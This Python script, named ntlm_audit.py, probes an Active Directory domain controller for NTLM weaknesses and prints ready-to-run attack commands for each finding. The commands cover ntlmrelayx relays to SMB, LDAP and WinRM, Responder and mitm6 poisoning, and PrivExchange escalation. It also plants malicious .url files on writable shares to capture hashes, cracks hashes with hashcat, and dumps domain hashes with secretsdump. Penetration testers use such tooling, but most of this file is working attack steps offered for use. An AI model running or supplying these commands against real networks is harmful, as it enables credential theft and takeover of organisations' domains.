#!/usr/bin/env python3
"""
ntlm_audit.py — NTLM Attack Surface Analyzer
Checks AD environment for NTLM-related attack vectors and suggests exploitation commands.
"""

import subprocess
import sys
import shutil
import socket
from getpass import getpass
from pathlib import Path

try:
    from rich.console import Console
    from rich.table import Table
    from rich.panel import Panel
    from rich.text import Text
    from rich import box
    from rich.prompt import Prompt
    from rich.columns import Columns
except ImportError:
    print("[!] pip install rich")
    sys.exit(1)

try:
    from impacket.smbconnection import SMBConnection
except ImportError:
    pass

try:
    from ldap3 import Server, Connection, ALL, NTLM, SUBTREE
except ImportError:
    pass

console = Console()

BANNER = r"""
 ███╗   ██╗████████╗██╗     ███╗   ███╗     █████╗ ██╗   ██╗██████╗ ██╗████████╗
 ████╗  ██║╚══██╔══╝██║     ████╗ ████║    ██╔══██╗██║   ██║██╔══██╗██║╚══██╔══╝
 ██╔██╗ ██║   ██║   ██║     ██╔████╔██║    ███████║██║   ██║██║  ██║██║   ██║
 ██║╚██╗██║   ██║   ██║     ██║╚██╔╝██║    ██╔══██║██║   ██║██║  ██║██║   ██║
 ██║ ╚████║   ██║   ███████╗██║ ╚═╝ ██║    ██║  ██║╚██████╔╝██████╔╝██║   ██║
 ╚═╝  ╚═══╝   ╚═╝   ╚══════╝╚═╝     ╚═╝    ╚═╝  ╚═╝ ╚═════╝ ╚═════╝ ╚═╝   ╚═╝
"""

# ── Risk levels ───────────────────────────────────────────────────────────────
CRITICAL = "CRITICAL"
HIGH     = "HIGH"
MEDIUM   = "MEDIUM"
LOW      = "LOW"
INFO     = "INFO"

RISK_COLOR = {
    CRITICAL: "bold red",
    HIGH:     "bold yellow",
    MEDIUM:   "yellow",
    LOW:      "cyan",
    INFO:     "dim",
}

# ── Finding dataclass ─────────────────────────────────────────────────────────
class Finding:
    def __init__(self, attack, risk, detail, commands=None, notes=""):
        self.attack   = attack
        self.risk     = risk
        self.detail   = detail
        self.commands = commands or []
        self.notes    = notes

findings: list[Finding] = []

# ──────────────────────────────────────────────────────────────────────────────
# HELPERS
# ──────────────────────────────────────────────────────────────────────────────

def banner():
    console.print(Text(BANNER, style="bold red"))
    console.print(Panel(
        "[bold white]NTLM Audit[/bold white] — Attack Surface Analyzer\n"
        "[dim]SMB Relay · LDAP Relay · NTLM Theft · Responder · mitm6 · PrivExchange[/dim]",
        border_style="red", expand=False
    ))
    console.print()

def section(title):
    console.print()
    console.rule(f"[bold yellow]{title}[/bold yellow]", style="yellow")

def ok(msg):   console.print(f"  [bold green][+][/bold green] {msg}")
def info(msg): console.print(f"  [bold cyan][*][/bold cyan] {msg}")
def warn(msg): console.print(f"  [bold yellow][!][/bold yellow] {msg}")
def err(msg):  console.print(f"  [bold red][-][/bold red] {msg}")
def vuln(msg): console.print(f"  [bold red][VULN][/bold red] {msg}")

def add_finding(attack, risk, detail, commands=None, notes=""):
    findings.append(Finding(attack, risk, detail, commands, notes))
    color = RISK_COLOR.get(risk, "white")
    console.print(f"  [bold red]►[/bold red] [{color}][{risk}][/{color}] {detail}")

def run_nxc(args: list, timeout=20) -> str:
    binary = shutil.which("nxc") or shutil.which("netexec") or shutil.which("crackmapexec")
    if not binary:
        return ""
    try:
        r = subprocess.run([binary] + args, capture_output=True, text=True, timeout=timeout)
        return r.stdout + r.stderr
    except Exception:
        return ""

def run_cmd(cmd: list, timeout=10) -> str:
    try:
        r = subprocess.run(cmd, capture_output=True, text=True, timeout=timeout)
        return r.stdout + r.stderr
    except Exception:
        return ""

# ──────────────────────────────────────────────────────────────────────────────
# INPUT
# ──────────────────────────────────────────────────────────────────────────────

def get_target():
    console.print(Panel("[bold]Target Configuration[/bold]", border_style="blue", expand=False))
    ip     = Prompt.ask("  [cyan]Target IP (DC)[/cyan]").strip()
    domain = Prompt.ask("  [cyan]Domain[/cyan]").strip()
    user   = Prompt.ask("  [cyan]Username[/cyan] [dim](blank = unauthenticated)[/dim]", default="").strip()
    password = getpass("  Password (hidden): ") if user else ""
    console.print()
    return ip, domain, user, password

# ──────────────────────────────────────────────────────────────────────────────
# 1. SMB SIGNING
# ──────────────────────────────────────────────────────────────────────────────

def check_smb_signing(ip, domain, user, password):
    section("① SMB Signing")
    info("Checking SMB signing on DC and other hosts...")

    # Check DC
    out = run_nxc(["smb", ip, "-u", user or "", "-p", password or ""])
    signing = True  # safe default
    signing_str = "unknown"

    for line in out.splitlines():
        if "signing:" in line.lower():
            if "signing:false" in line.lower().replace(" ", ""):
                signing = False
                signing_str = "False"
            elif "signing:true" in line.lower().replace(" ", ""):
                signing = True
                signing_str = "True"
            # extract OS info
            if "name:" in line:
                info(line.strip().split("] ", 1)[-1] if "] " in line else line.strip())
            break

    if signing_str == "unknown":
        # try impacket
        try:
            smb = SMBConnection(ip, ip, timeout=8)
            smb.negotiateSession()
            signing = smb._SMBConnection__isSigningRequired
            signing_str = str(signing)
            smb.close()
        except Exception:
            pass

    if not signing or signing_str.lower() == "false":
        add_finding(
            "SMB Relay (ntlmrelayx)",
            CRITICAL,
            f"SMB Signing is DISABLED on {ip} — NTLM relay attacks are possible",
            commands=[
                f"# Capture & relay to DC",
                f"sudo ntlmrelayx.py -tf targets.txt -smb2support",
                f"sudo responder -I tun0 -wPv",
                f"",
                f"# Relay to specific target",
                f"sudo ntlmrelayx.py -t smb://{ip} -smb2support -i",
                f"",
                f"# With credentials dump",
                f"sudo ntlmrelayx.py -t smb://{ip} -smb2support --no-http-server",
            ],
            notes="Combine with Responder (disable SMB/HTTP) for hash capture"
        )
    else:
        ok(f"SMB Signing is ENABLED on {ip} — direct SMB relay not possible")
        info("Signing enabled doesn't prevent LDAP relay or other vectors")

    # scan subnet for hosts with signing disabled (optional quick check)
    info("Scanning for other hosts with signing disabled (nxc sweep)...")
    subnet = ".".join(ip.split(".")[:3]) + ".0/24"
    out2 = run_nxc(["smb", subnet, "--gen-relay-list", "/tmp/ntlm_targets.txt"], timeout=30)
    targets = []
    try:
        t = Path("/tmp/ntlm_targets.txt")
        if t.exists() and t.stat().st_size > 0:
            targets = t.read_text().strip().splitlines()
    except Exception:
        pass

    if targets:
        add_finding(
            "SMB Relay (subnet)",
            CRITICAL,
            f"{len(targets)} host(s) with SMB signing disabled found in subnet",
            commands=[
                f"sudo ntlmrelayx.py -tf /tmp/ntlm_targets.txt -smb2support",
                f"# Targets: {', '.join(targets[:5])}{'...' if len(targets) > 5 else ''}",
            ]
        )
        ok(f"Relay target list saved → /tmp/ntlm_targets.txt")
    else:
        info("No additional relay targets found in subnet (or sweep skipped)")

# ──────────────────────────────────────────────────────────────────────────────
# 2. LDAP SIGNING & CHANNEL BINDING
# ──────────────────────────────────────────────────────────────────────────────

def check_ldap_signing(ip, domain, user, password):
    section("② LDAP Signing & Channel Binding")

    # nxc ldap check
    info("Checking LDAP signing requirements...")
    out = run_nxc(["ldap", ip, "-u", user or "", "-p", password or "",
                   *(["-d", domain] if domain else []),
                   "-M", "ldap-checker"])

    ldap_signing    = None
    channel_binding = None

    for line in out.splitlines():
        l = line.lower()
        if "ldap signing" in l:
            ldap_signing = "not required" in l or "false" in l
        if "channel binding" in l:
            channel_binding = "not required" in l or "false" in l or "never" in l

    # Also try direct LDAP connect without signing to probe
    if ldap_signing is None:
        try:
            from ldap3 import Server, Connection, SIMPLE, SUBTREE
            srv  = Server(f"ldap://{ip}", connect_timeout=5)
            conn = Connection(srv, auto_bind=True)  # anonymous, no signing
            ldap_signing = True  # connected without signing = not required
            conn.unbind()
        except Exception:
            ldap_signing = False

    if ldap_signing:
        add_finding(
            "LDAP Relay (ntlmrelayx)",
            HIGH,
            "LDAP Signing NOT required — NTLM relay to LDAP possible (ACL abuse, shadow creds, RBCD)",
            commands=[
                f"# Relay to LDAP — add computer account",
                f"sudo ntlmrelayx.py -t ldap://{ip} --add-computer EVILPC 'Password123!'",
                f"",
                f"# Relay to LDAPS — shadow credentials / RBCD",
                f"sudo ntlmrelayx.py -t ldaps://{ip} --shadow-credentials --shadow-target 'targetuser'",
                f"",
                f"# Relay to LDAP — dump domain info",
                f"sudo ntlmrelayx.py -t ldap://{ip} --dump-laps --dump-adcs",
            ],
            notes="Pair with PetitPotam, PrinterBug, or Responder for coercion"
        )
    else:
        ok("LDAP Signing appears required — direct LDAP relay may fail")

    if channel_binding is not None:
        if channel_binding:
            add_finding(
                "LDAPS Channel Binding",
                MEDIUM,
                "LDAPS Channel Binding NOT enforced — LDAPS relay may be possible",
                commands=[
                    f"sudo ntlmrelayx.py -t ldaps://{ip} --remove-mic --add-computer EVILPC",
                ]
            )
        else:
            ok("LDAPS Channel Binding enforced")

# ──────────────────────────────────────────────────────────────────────────────
# 3. WRITABLE SHARES → NTLM THEFT
# ──────────────────────────────────────────────────────────────────────────────

def check_writable_shares(ip, domain, user, password):
    section("③ Writable Shares (NTLM Theft)")

    if not user:
        warn("No credentials — skipping writable share check")
        return

    info("Enumerating shares and testing write access...")
    try:
        from impacket.smbconnection import SMBConnection
        smb = SMBConnection(ip, ip, timeout=10)
        smb.login(user, password, domain)
        shares = smb.listShares()

        writable = []
        for sh in shares:
            name  = sh["shi1_netname"][:-1]
            stype = {0: "Disk", 1: "Print", 3: "IPC"}.get(sh["shi1_type"] & 0x3, "?")
            if stype != "Disk":
                continue
            # test read
            try:
                smb.listPath(name, "*")
            except Exception:
                continue
            # test write — try creating a temp file
            test_file = "ntlm_audit_test.tmp"
            try:
                tid = smb.connectTree(name)
                fid = smb.createFile(tid, f"\\{test_file}")
                smb.closeFile(tid, fid)
                smb.deleteFiles(name, f"\\{test_file}")
                writable.append(name)
            except Exception:
                pass

        if writable:
            for share_name in writable:
                add_finding(
                    "NTLM Theft",
                    HIGH,
                    f"Writable share found: \\\\{ip}\\{share_name} — plant .lnk/.url/.scf for hash capture",
                    commands=[
                        f"# Plant a malicious .url file (hash capture when folder is browsed)",
                        f'echo "[InternetShortcut]\\nURL=file://YOUR_IP/share\\nIconFile=\\\\\\\\YOUR_IP\\\\share\\\\icon.ico\\nIconIndex=1" > evil.url',
                        f"smbclient \\\\\\\\{ip}\\\\{share_name} -U '{domain}\\\\{user}' -c 'put evil.url'",
                        f"",
                        f"# Start Responder to capture the hash",
                        f"sudo responder -I tun0 -wPv",
                        f"",
                        f"# Or use ntlm_theft tool to generate all file types",
                        f"python3 ntlm_theft.py -g all -s YOUR_IP -f stolen",
                        f"smbclient \\\\\\\\{ip}\\\\{share_name} -U '{domain}\\\\{user}' -c 'put stolen.url'",
                    ],
                    notes="Hash capture requires Responder or ntlmrelayx listening on your IP"
                )
        else:
            ok("No writable shares found (or no write access with current credentials)")

        smb.logoff()
    except Exception as e:
        err(f"Share check failed: {e}")

# ──────────────────────────────────────────────────────────────────────────────
# 4. WebDAV / HTTP NTLM
# ──────────────────────────────────────────────────────────────────────────────

def check_webdav(ip, domain, user, password):
    section("④ WebDAV / HTTP Services")

    info("Checking for WebDAV and HTTP services...")

    # Check common HTTP ports
    http_ports = [80, 443, 8080, 8443, 5985]
    open_http  = []
    for port in http_ports:
        try:
            s = socket.create_connection((ip, port), timeout=3)
            s.close()
            open_http.append(port)
        except Exception:
            pass

    if open_http:
        info(f"Open HTTP port(s): {open_http}")

    # Check WebDAV specifically (port 80/443)
    for port in [80, 443]:
        if port not in open_http:
            continue
        scheme = "https" if port == 443 else "http"
        try:
            import urllib.request
            req = urllib.request.Request(
                f"{scheme}://{ip}/",
                method="OPTIONS"
            )
            req.add_header("User-Agent", "Mozilla/5.0")
            try:
                resp = urllib.request.urlopen(req, timeout=5)
                headers = dict(resp.headers)
                if "DAV" in str(headers) or "dav" in str(headers):
                    add_finding(
                        "WebDAV NTLM Relay",
                        HIGH,
                        f"WebDAV enabled on {scheme}://{ip}:{port} — NTLM relay over HTTP possible",
                        commands=[
                            f"# WebDAV forces NTLM auth — relay to LDAP/SMB",
                            f"sudo ntlmrelayx.py -t ldap://{ip} --no-smb-server --http-port 80",
                            f"",
                            f"# Coerce auth via WebDAV",
                            f"python3 WebClientServiceScanner.py {ip}",
                        ]
                    )
            except Exception:
                pass
        except Exception:
            pass

    # Check for WinRM (5985) — NTLM over HTTP
    if 5985 in open_http:
        add_finding(
            "WinRM NTLM",
            MEDIUM,
            f"WinRM (5985) open on {ip} — NTLM relay to WinRM possible",
            commands=[
                f"sudo ntlmrelayx.py -t http://{ip}:5985/wsman -smb2support",
                f"# After relay: evil-winrm -i {ip} -u relayed_user",
            ]
        )

    # nxc webdav module
    out = run_nxc(["smb", ip, "-u", user or "", "-p", password or "",
                   "-M", "webdav"])
    for line in out.splitlines():
        if "webdav" in line.lower() and ("true" in line.lower() or "running" in line.lower()):
            add_finding(
                "WebDAV (WebClient Service)",
                HIGH,
                f"WebClient service running on {ip} — UNC path coercion via WebDAV",
                commands=[
                    f"# Trigger auth via WebDAV UNC path",
                    f"responder -I tun0 -wPdv",
                    f"# Then use coerce tool:",
                    f"python3 coercer.py -u {user} -p '{password}' -d {domain} -t {ip} -l YOUR_IP",
                ]
            )
            break

    if not open_http:
        ok("No HTTP services detected on common ports")

# ──────────────────────────────────────────────────────────────────────────────
# 5. LLMNR / NBT-NS
# ──────────────────────────────────────────────────────────────────────────────

def check_llmnr(ip, domain, user, password):
    section("⑤ LLMNR / NBT-NS (Responder)")

    info("Checking LLMNR and NBT-NS status via nxc...")

    out = run_nxc(["smb", ip, "-u", user or "", "-p", password or "",
                   *(["-d", domain] if domain else []),
                   "-M", "nopac"])  # side-check

    # Check via nxc protocols module
    out2 = run_nxc(["smb", ip, "-u", user or "", "-p", password or "",
                    "--gen-relay-list", "/dev/null"])

    # LLMNR runs on UDP 5355, NBT-NS on UDP 137
    llmnr_open  = False
    nbtns_open  = False

    for port, name in [(5355, "LLMNR"), (137, "NBT-NS")]:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s.settimeout(2)
            s.sendto(b"\x00" * 12, (ip, port))
            s.recvfrom(512)
            if name == "LLMNR":
                llmnr_open = True
            else:
                nbtns_open = True
            s.close()
        except Exception:
            pass

    # Even if we can't confirm, note the risk if signing is off
    add_finding(
        "LLMNR/NBT-NS Poisoning",
        HIGH,
        "LLMNR/NBT-NS poisoning possible if not disabled via GPO — Responder can capture hashes",
        commands=[
            "# Capture NTLMv2 hashes passively",
            "sudo responder -I tun0 -wPdv",
            "",
            "# Crack captured hashes",
            "hashcat -m 5600 captured.txt /usr/share/wordlists/rockyou.txt",
            "john --wordlist=/usr/share/wordlists/rockyou.txt captured.txt",
            "",
            "# Or relay instead of crack",
            f"sudo ntlmrelayx.py -tf /tmp/ntlm_targets.txt -smb2support",
            "sudo responder -I tun0 --lm -v  # disable SMB/HTTP in Responder.conf first",
        ],
        notes="Disable SMB and HTTP in /etc/responder/Responder.conf when relaying"
    )

# ──────────────────────────────────────────────────────────────────────────────
# 6. IPv6 / mitm6
# ──────────────────────────────────────────────────────────────────────────────

def check_ipv6(ip, domain, user, password):
    section("⑥ IPv6 / mitm6")

    info("Checking IPv6 availability...")

    # Check if target responds to IPv6
    ipv6_available = False
    try:
        result = run_cmd(["ping6", "-c", "1", "-W", "2", f"ff02::1%eth0"])
        if "1 received" in result or "bytes from" in result:
            ipv6_available = True
    except Exception:
        pass

    # Check via nxc
    out = run_nxc(["smb", ip, "-u", user or "", "-p", password or "",
                   "-M", "ipv6"])
    for line in out.splitlines():
        if "ipv6" in line.lower() and ("true" in line.lower() or "enabled" in line.lower()):
            ipv6_available = True

    # IPv6 is commonly enabled by default on Windows — flag as likely
    add_finding(
        "mitm6 / IPv6 DNS Takeover",
        HIGH,
        "IPv6 is likely enabled on Windows hosts by default — mitm6 DNS takeover possible",
        commands=[
            f"# Step 1: Run mitm6 to become IPv6 DNS",
            f"sudo mitm6 -d {domain}",
            f"",
            f"# Step 2: Run ntlmrelayx to relay auth",
            f"sudo ntlmrelayx.py -6 -t ldaps://{ip} -wh WPADFAKESERVER.{domain} --add-computer",
            f"",
            f"# Full attack (separate terminals):",
            f"sudo mitm6 -d {domain} --interface tun0",
            f"sudo ntlmrelayx.py -6 -t ldaps://{ip} -wh fakewpad.{domain} --delegate-access",
        ],
        notes="Most effective when relaying to LDAPS. Works even with SMB signing enabled."
    )

# ──────────────────────────────────────────────────────────────────────────────
# 7. EXCHANGE / PrivExchange
# ──────────────────────────────────────────────────────────────────────────────

def check_exchange(ip, domain, user, password):
    section("⑦ Exchange / PrivExchange")

    info("Checking for Exchange server presence...")

    exchange_found = False
    exchange_ip    = None

    # Check via LDAP for Exchange objects
    if user and domain:
        try:
            from ldap3 import Server, Connection, ALL, NTLM, SUBTREE
            base = ",".join(f"DC={p}" for p in domain.split("."))
            srv  = Server(f"ldap://{ip}", get_info=ALL, connect_timeout=8)
            conn = Connection(srv, user=f"{domain}\\{user}", password=password,
                              authentication=NTLM, auto_bind=True)
            conn.search(base,
                        "(objectClass=msExchExchangeServer)",
                        SUBTREE,
                        attributes=["cn", "networkAddress"])
            if conn.entries:
                exchange_found = True
                for e in conn.entries:
                    info(f"Exchange server found: [bold]{e.cn}[/bold]")
                    if e.networkAddress:
                        for addr in e.networkAddress:
                            if "ncacn_ip_tcp" in str(addr).lower():
                                exchange_ip = str(addr).split(":")[-1]
            conn.unbind()
        except Exception as e:
            pass

    # Check common Exchange ports
    for port in [443, 25, 587]:
        try:
            s = socket.create_connection((ip, port), timeout=3)
            s.close()
            if port == 443:
                exchange_found = True
                exchange_ip    = ip
        except Exception:
            pass

    # Also check nxc
    out = run_nxc(["smb", ip, "-u", user or "", "-p", password or "",
                   "-M", "exchange"])
    for line in out.splitlines():
        if "exchange" in line.lower():
            exchange_found = True

    if exchange_found:
        target = exchange_ip or ip
        add_finding(
            "PrivExchange / Exchange Relay",
            CRITICAL,
            f"Exchange server detected — PrivExchange & EWS NTLM relay attacks possible",
            commands=[
                f"# PrivExchange — push Exchange to authenticate to us",
                f"python3 privexchange.py -ah YOUR_IP {target} -u {user} -p '{password}' -d {domain}",
                f"",
                f"# Relay Exchange auth to LDAP (DCSync rights)",
                f"sudo ntlmrelayx.py -t ldap://{ip} --escalate-user {user}",
                f"",
                f"# EWS coercion",
                f"python3 privexchange.py -ah YOUR_IP -u {user} -p '{password}' -d {domain} {target}",
                f"",
                f"# After getting DCSync: dump hashes",
                f"secretsdump.py {domain}/{user}:'{password}'@{ip}",
            ],
            notes="PrivExchange grants Exchange machine account DCSync rights by default (pre-2019 CU)"
        )
    else:
        ok("No Exchange server detected")

# ──────────────────────────────────────────────────────────────────────────────
# FINAL REPORT
# ──────────────────────────────────────────────────────────────────────────────

def print_report(ip, domain, user):
    console.print()
    console.rule("[bold red]═══ NTLM AUDIT REPORT ═══[/bold red]", style="red")
    console.print()

    if not findings:
        console.print(Panel("[green]No NTLM attack vectors found.[/green]",
                            border_style="green", expand=False))
        return

    # Sort by risk
    order = {CRITICAL: 0, HIGH: 1, MEDIUM: 2, LOW: 3, INFO: 4}
    sorted_findings = sorted(findings, key=lambda f: order.get(f.risk, 5))

    # Summary table
    t = Table("Attack Vector", "Risk", "Detail", box=box.SIMPLE_HEAVY, border_style="dim")
    t.add_column("Attack Vector", style="bold white", no_wrap=True)
    t.add_column("Risk",  no_wrap=True)
    t.add_column("Detail")
    for f in sorted_findings:
        color = RISK_COLOR.get(f.risk, "white")
        t.add_row(f.attack, Text(f.risk, style=color), f.detail)
    console.print(t)

    # Detailed commands per finding
    for f in sorted_findings:
        if not f.commands:
            continue
        color = RISK_COLOR.get(f.risk, "white")
        console.print()
        console.print(Panel(
            "\n".join(f"  [dim]$[/dim] [bold green]{c}[/bold green]"
                      if c.strip() and not c.strip().startswith("#") and not c.strip() == ""
                      else f"  [dim]{c}[/dim]"
                      for c in f.commands)
            + (f"\n\n  [dim italic]Note: {f.notes}[/dim italic]" if f.notes else ""),
            title=f"[{color}][{f.risk}][/{color}] [bold]{f.attack}[/bold]",
            border_style=color.split()[-1] if " " in color else color,
            expand=False
        ))

    # Risk summary
    counts = {}
    for f in findings:
        counts[f.risk] = counts.get(f.risk, 0) + 1

    summary_parts = []
    for level in [CRITICAL, HIGH, MEDIUM, LOW]:
        if level in counts:
            color = RISK_COLOR[level]
            summary_parts.append(f"[{color}]{counts[level]} {level}[/{color}]")

    console.print()
    console.print(Panel(
        f"[bold]Target:[/bold]  {ip}  ({domain})\n"
        f"[bold]User:[/bold]    {user or 'unauthenticated'}\n"
        f"[bold]Findings:[/bold] " + "  ".join(summary_parts),
        title="[bold red]Summary[/bold red]",
        border_style="red", expand=False
    ))

# ──────────────────────────────────────────────────────────────────────────────
# MAIN
# ──────────────────────────────────────────────────────────────────────────────

def main():
    banner()
    ip, domain, user, password = get_target()

    console.print(Panel(
        f"[bold]Target:[/bold] {ip}\n"
        f"[bold]Domain:[/bold] {domain}\n"
        f"[bold]User:[/bold]   {user or '[dim]unauthenticated[/dim]'}",
        title="[bold]Scan Config[/bold]", border_style="blue", expand=False
    ))

    check_smb_signing(ip, domain, user, password)
    check_ldap_signing(ip, domain, user, password)
    check_writable_shares(ip, domain, user, password)
    check_webdav(ip, domain, user, password)
    check_llmnr(ip, domain, user, password)
    check_ipv6(ip, domain, user, password)
    check_exchange(ip, domain, user, password)
    print_report(ip, domain, user)


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        console.print("\n[bold red]Interrupted.[/bold red]")
        sys.exit(0)

